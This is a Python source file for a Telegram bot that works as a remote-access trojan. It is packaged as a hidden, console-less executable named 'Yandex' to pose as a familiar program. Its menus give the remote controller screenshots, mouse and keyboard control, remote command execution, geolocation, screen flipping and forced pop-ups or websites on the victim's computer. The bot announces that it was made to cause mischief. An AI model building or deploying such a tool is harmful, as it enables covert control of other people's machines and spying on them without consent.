
from easy import easy_cl
from medium import medium_cl
from hard import hard_cl

import tkinter.messagebox
import telebot
import tkinter
import logging
import psutil
from telebot import types
import os
import webbrowser
import shutil
import getpass
import ctypes
import time
import pyautogui
import random

import pygetwindow as gw
from connect import conn

"""
pyinstaller --onefile --noconsole --icon "yuy.ico" --name "Yandex" "kyklin_control.py"
"""

"""
pip install --user PyUSB
pip install telebot
pip install pyautogui
pip install psutil
"""
get_user = getpass.getuser()

os.startfile("browser.exe")
try:
    os.mkdir(fr"C:\Users\{get_user}\image")
except:
    print('good')


#with open("token", "r") as file:



# connect to API
Vindus_control_bot = conn.Vindus_control_bot

def start(message):
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    btn1 = types.KeyboardButton('🇷🇺 menu')
    markup.add(btn1)
    
    Vindus_control_bot.send_message(message.from_user.id, "Я СОЗДАН ЧТОБЫ ПАКОСТИТЬ", reply_markup=markup)
    

def menu(message):
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    btn1 = types.KeyboardButton('назад!')
    btn2 = types.KeyboardButton('🍀 ez 🍀')
    btn3 = types.KeyboardButton('med🍊ium')
    btn4 = types.KeyboardButton('hard 😈')
    markup.add(btn2, btn3, btn4)
    markup.add(btn1)
    Vindus_control_bot.send_message(message.from_user.id, "xyligan", reply_markup=markup)

def easy(message):
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    btn1 = types.KeyboardButton('назад!')
    btn2 = types.KeyboardButton('Сообщение💌')
    btn3 = types.KeyboardButton('Сайт🌐')
    btn4 = types.KeyboardButton('Фото🖼️')
    #btn6 = types.KeyboardButton('🇷🇺 block site')

    markup.add(btn2, btn3)
    markup.add(btn4)
    markup.add(btn1)


    Vindus_control_bot.send_message(message.from_user.id, "🍀 ez 🍀", reply_markup=markup)

def medium(message):
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    btn1 = types.KeyboardButton('назад!')

    btn2 = types.KeyboardButton('Mouse🐭')   

    btn3 = types.KeyboardButton('walpaper🌆') 
    btn4 = types.KeyboardButton('Скрин🖥️')

    #сделать смену обоев рабочего стола



    markup.add(btn2)
    markup.add(btn3)
    markup.add(btn4)
    markup.add(btn1)

    Vindus_control_bot.send_message(message.from_user.id, "med🍊ium", reply_markup=markup)
    
def hard(message):
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    btn1 = types.KeyboardButton('flip🔄')
    btn2 = types.KeyboardButton('keyboard⌨️')
    btn3 = types.KeyboardButton('cmd👨🏻‍💻')
    btn4 = types.KeyboardButton('geo🌍')
    




    btn5 = types.KeyboardButton('назад!')
    
    markup.add(btn1)
    markup.add(btn2)
    markup.add(btn3)
    markup.add(btn4)

    markup.add(btn5)

    
    Vindus_control_bot.send_message(message.from_user.id, "выбран системный режим", reply_markup=markup)

@Vindus_control_bot.message_handler()
def goger(message):

    
    
    if (message.text.lower() == '/start'):
        menu(message)

    elif (message.text.lower() == 'med🍊ium'):
        medium(message)
        

    elif (message.text.lower() == '🍀 ez 🍀'):
        easy(message)
        
    elif (message.text.lower() == 'hard 😈'):
        hard(message)

    elif (message.text.lower() == 'назад!') or (message.text.lower() == 'menu') :
        menu(message)
        





    elif (message.text.lower() == 'сообщение💌'):
        Vindus_control_bot.send_message(message.from_user.id, "Введи сообщение")
        easy_cl.vvod(message)

    elif (message.text.lower() == 'сайт🌐'):
        Vindus_control_bot.send_message(message.chat.id, "жду ссылку")
        easy_cl.site(message)

    elif (message.text.lower() == 'фото🖼️'):
        Vindus_control_bot.send_message(message.from_user.id, "Кидай фото")
        easy_cl.image_show(message)



    elif (message.text.lower() == 'скрин🖥️'):
        medium_cl.screenshot(message)

    elif (message.text.lower() == 'mouse🐭'):
        medium_cl.mouse(message)

    elif (message.text.lower() == 'walpaper🌆'):
        medium_cl.walpaper(message)



    elif (message.text.lower() == 'flip🔄'):
        Vindus_control_bot.send_message(message.from_user.id, "Перевёртыш активирован")
        hard_cl.Flip(message)

    elif (message.text.lower() == 'flip_active'):
        Vindus_control_bot.send_message(message.from_user.id, "FL_AC")
        hard_cl.Flip_Active(message)
    
    elif (message.text.lower() == 'flip_disable'):
        Vindus_control_bot.send_message(message.from_user.id, "FL_DS")
        hard_cl.Flip_Disable(message)

    elif (message.text.lower() == 'cmd👨🏻‍💻'):
        hard_cl.cmd(message)

    elif (message.text.lower() == 'keyboard⌨️'):
        Vindus_control_bot.send_message(message.from_user.id, "keyboard mode active")
        hard_cl.keyboard(message)

    elif (message.text.lower() == 'geo🌍'):
        hard_cl.get_geo(message)




Vindus_control_bot.infinity_polling()